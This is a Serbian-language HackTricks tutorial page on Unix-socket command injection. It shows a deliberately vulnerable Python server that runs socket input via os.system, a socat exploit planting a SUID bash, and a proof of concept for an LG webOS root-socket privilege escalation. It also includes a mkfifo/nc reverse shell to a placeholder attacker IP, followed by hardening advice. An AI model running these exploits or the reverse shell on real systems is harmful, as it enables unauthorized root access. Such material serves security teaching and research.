# <span class="translation-source-anchor" id="socket-command-injection"></span>Убацивање команди преко сокета

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Пример повезивања са сокетом у Пајтону

У следећем примеру **креира се Unix сокет** (`/tmp/socket_test.s`) и све што се **прими** биће **извршено** помоћу `os.system`.Знам да ово нећете наћи у стварном свету, али циљ овог примера је да видимо како изгледа код који користи Unix сокете и како да обрадимо улаз у најгорем могућем случају.

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

**Покрените** код помоћу Пајтона: `python s.py` и **проверите како сокет ослушкује**:

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**Искоришћавање**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>Студија случаја: ескалација привилегија покренута сигналом преко UNIX сокета у власништву root корисника (LG webOS)

Неки привилеговани демони излажу UNIX сокет у власништву root корисника који прихвата непоуздан улаз и повезује привилеговане радње са ИД-овима нити и сигналима. Ако протокол омогућава непривилегованом клијенту да утиче на то која ће изворна нит бити циљана, можда ћете моћи да покренете привилеговану путању кода и ескалирате привилегије.<sup>[[1]](#references)[[2]](#references)</sup>

Примарни опис и објава рањивости описују следећи низ радњи.<sup>[[1]](#references)[[2]](#references)</sup>

Уочени образац:
- Повежите се са сокетом у власништву root корисника (нпр. /tmp/remotelogger).
- Направите нит и прибавите њен изворни ИД нити (TID).
- Пошаљите TID (упакован) и допуните га попуњавањем као захтев; примите потврду пријема.
- Пошаљите одређени сигнал том TID-у да бисте покренули привилеговано понашање.

Сажети PoC у наставку прати тај низ радњи.<sup>[[1]](#references)[[2]](#references)</sup>
Минимални нацрт PoC-а:

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

Да бисте добили root љуску, може се користити једноставан образац са именованом цеви и nc-ом.<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- Ова врста грешака настаје када се верује вредностима изведеним из стања непривилегованог клијента (TID) и оне повежу са привилегованим обрађивачима сигнала или логиком.<sup>[[1]](#references)</sup>
- Ојачајте заштиту тако што ћете проверити акредитиве на сокету, валидирати формате порука и раздвојити привилеговане операције од споља достављених идентификатора нити.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Jailbreak webOS из забаве (само из забаве)](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [LG WebOS TV: прелазак путањом, заобилажење аутентификације и потпуно преузимање уређаја (SSD објава)](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
